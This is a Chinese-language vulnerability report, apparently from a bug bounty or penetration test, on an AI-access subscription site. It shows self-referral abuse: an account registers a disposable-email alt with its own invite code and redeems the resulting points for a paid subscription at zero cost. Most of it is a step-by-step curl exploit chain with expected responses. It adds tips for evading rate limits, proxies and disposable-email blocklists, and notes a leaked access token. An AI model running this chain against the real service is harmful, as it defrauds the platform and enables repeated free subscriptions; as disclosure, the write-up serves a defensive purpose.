# AIPRO 直登站：自邀返利 → 积分商城 → 零成本付费订阅（完整复现链）

## 结论一句话
服务端在「邀请新用户注册」奖励发放时不校验被邀请人是否与邀请人属于同一实体，
账号 A 用自己的 invite_code 注册一次性邮箱小号 B，A 立即 +100 积分；
该 100 积分在积分商城以**空 body** 兑换名义价 30 USD 的
「GPT直登站100次套餐（天卡）1天」，订阅真实落为 `status=active`、
`order.final_amount=0`、`payment_method=points_mall`。全程零付款、零消费。

## 前置条件
1. 一个已注册且**邮箱已验证**的账号 A，持有其 JWT 与自己的 `invite_code`
   （本例 A 的 user_id 形如 UUID，invite_code 为 8 位大写字母）。
2. 一个可与外界收发的一次性邮箱 B（Guerrilla Mail 一类即可，无需自有域名）。
3. 全程串行、请求间隔 ≥2.5~3 秒；先只建 1 个小号再做定性。

## 复现步骤（curl，直连 `--noproxy '*'`）

```bash
H=https://<target>
A_TOKEN='<REDACTED>'
INV='<A_INVITE_CODE>'
B_MAIL='<一次性邮箱>'
B_PASS='<B 口令>'
C="curl -sS -k --noproxy '*' -H Accept:application/json"
J='Content-Type: application/json'

# 1) 基线：确认 A 账面为 0（排除后续数值来自历史存量）
$C "$H/api/v1/points/balance" -H "Authorization: Bearer $A_TOKEN"
#   -> 200 {"balance":0}

# 2) 给 B 的邮箱投验证码
$C -X POST "$H/api/v1/auth/send-verification-code" -H "$J" \
   -d "{\"email\":\"$B_MAIL\"}"
#   -> 200 {"message":"Verification code sent to your email"}
#   收件箱：From 平台自有邮箱，主题「验证码 - <平台名>」，6 位数字码，有效期 10 分钟

# 3) 校验验证码（未做这步直接注册会回 400「邮箱未验证，请先完成验证码验证」）
$C -X POST "$H/api/v1/auth/verify-code" -H "$J" \
   -d "{\"email\":\"$B_MAIL\",\"code\":\"<邮件中6位码>\"}"
#   -> 200 {"message":"Email verified successfully"}

# 4) ★关键：用 A 自己的邀请码注册 B
$C -X POST "$H/api/v1/auth/register" -H "$J" \
   -d "{\"email\":\"$B_MAIL\",\"password\":\"$B_PASS\",\"agreed_to_terms\":true,\"invite_code\":\"$INV\"}"
#   -> 201 {"message":"Registration successful..."}
#   无「不能使用自己的邀请码」/「邀请无效」/「邀请码错误」，亦无 400/403
#   B 登录后 GET /api/v1/me 显示 invited_by = A 的 user_id（证明绑定关系确实建立）

# 5) A 余额即时变化（B 尚未付款、未使用任何服务）
$C "$H/api/v1/points/balance" -H "Authorization: Bearer $A_TOKEN"
#   -> 200 {"balance":100}

# 6) 积分来源取证（应为全库唯一一条流水）
$C "$H/api/v1/points/transactions" -H "Authorization: Bearer $A_TOKEN"
#   -> {"data":[{"change":100,"balance_after":100,"category":"reward",
#        "source":"活动奖励","description":"邀请新用户注册"}],"total":1}
#   A 的 /api/v1/me 中 invite_count 同步 0 -> 1

# 7) 取当前在架商品 id（不要抄死值）
$C "$H/api/v1/points/mall/items"
#   -> 取 is_active=true 的条目，字段含 id / points_price / reward_type=product / product_id

# 8) ★空 body 兑换（不传 price / quantity）
$C -X POST "$H/api/v1/points/mall/items/<ITEM_ID>/redeem" \
   -H "Authorization: Bearer $A_TOKEN" -H "$J" -d '{}'
#   -> 200 {"message":"兑换成功","points_spent":100,"balance_after":0,
#        "order_no":"ORD...","subscription_id":"<uuid>",
#        "subscription_expires_at":"<ISO8601>","reward_type":"product"}
#   响应里带的是「订阅生效信息」，不只是订单号

# 9) ★决定性证据：商品真实发放
$C "$H/api/v1/subscriptions" -H "Authorization: Bearer $A_TOKEN"
#   -> [{"status":"active","expires_at":"...",
#        "product":{"name":"...100次套餐（天卡）1天","price":30,"currency":"USD",
#                   "point_quota":200,"plan_type":"daily","duration":1,"is_active":true},
#        "order":{"amount":30,"discount_amount":30,"final_amount":0,"status":"paid",
#                 "payment_method":"points_mall","paid_at":"..."}}]
```

## 判据（缺一条都不能算成立）
1. `register` 返回 201 且**没有任何自邀拦截文案**（不是 400/403）。
2. B 的 `/api/v1/me` 中 `invited_by` 等于 A 的 user_id —— 证明服务端确实建立了邀请绑定。
3. A 余额 0 → 100，且 `/api/v1/points/transactions` 只有这一条、描述为「邀请新用户注册」。
4. `redeem` 响应中同时出现 `subscription_id` 与 `subscription_expires_at`。
5. `/api/v1/subscriptions` 里该订阅 `status=active`，`product.price=30 USD`，
   而 `order.final_amount=0`、`payment_method=points_mall`。

## 失败 / 假阴性常见原因
- **跳过邮箱验证**：直接注册回 `400 {"error":"邮箱未验证，请先完成验证码验证"}`。
  这说明验证码是真实门禁（不是可以跳过的装饰），先补 verify-code 再试。
- **一次性邮箱域名被静态黑名单**：换域重试；本例 guerrillamailblock.com 可正常收信，
  且来信来自平台自有信源而非第三方邮件服务。
- **请求过快**：429 / 520 / 临时封禁。保持串行、间隔 ≥2.5~3s，别并发批量。
- **走平台 mitm / 出口代理**：响应长度与文案会被改写，导致「注册成功」被误判成失败。
  一律 `curl --noproxy '*'`（或 requests `trust_env=False`）直连。
- **item_id 抄死值**：商品可能下架或换 UUID，先 `GET /api/v1/points/mall/items`
  取当前 `is_active=true` 的条目。

## 影响与成本
单个账号每轮只需 1 个一次性邮箱 + 1 封验证码邮件，即可净得 100 积分并兑换
名义价 30 USD 的付费订阅；本轮严格按硬边界只做 1 轮小号，
**未测第 2 次自邀与频率上限**，故实际可放大倍数不作主张。

## 附带观察（本轮未验证，不可当结论引用）
- 商城条目 `total_quantity` / `remaining_quantity` 均为 0 时兑换仍成功 →
  库存闸门对这类「奖励型 product」条目疑似未生效。
- `GET /api/v1/me` 响应体明文回吐 `access_token`（UUID 形态），
  疑似构成第二套用户面 API 凭据，用途本轮未验证。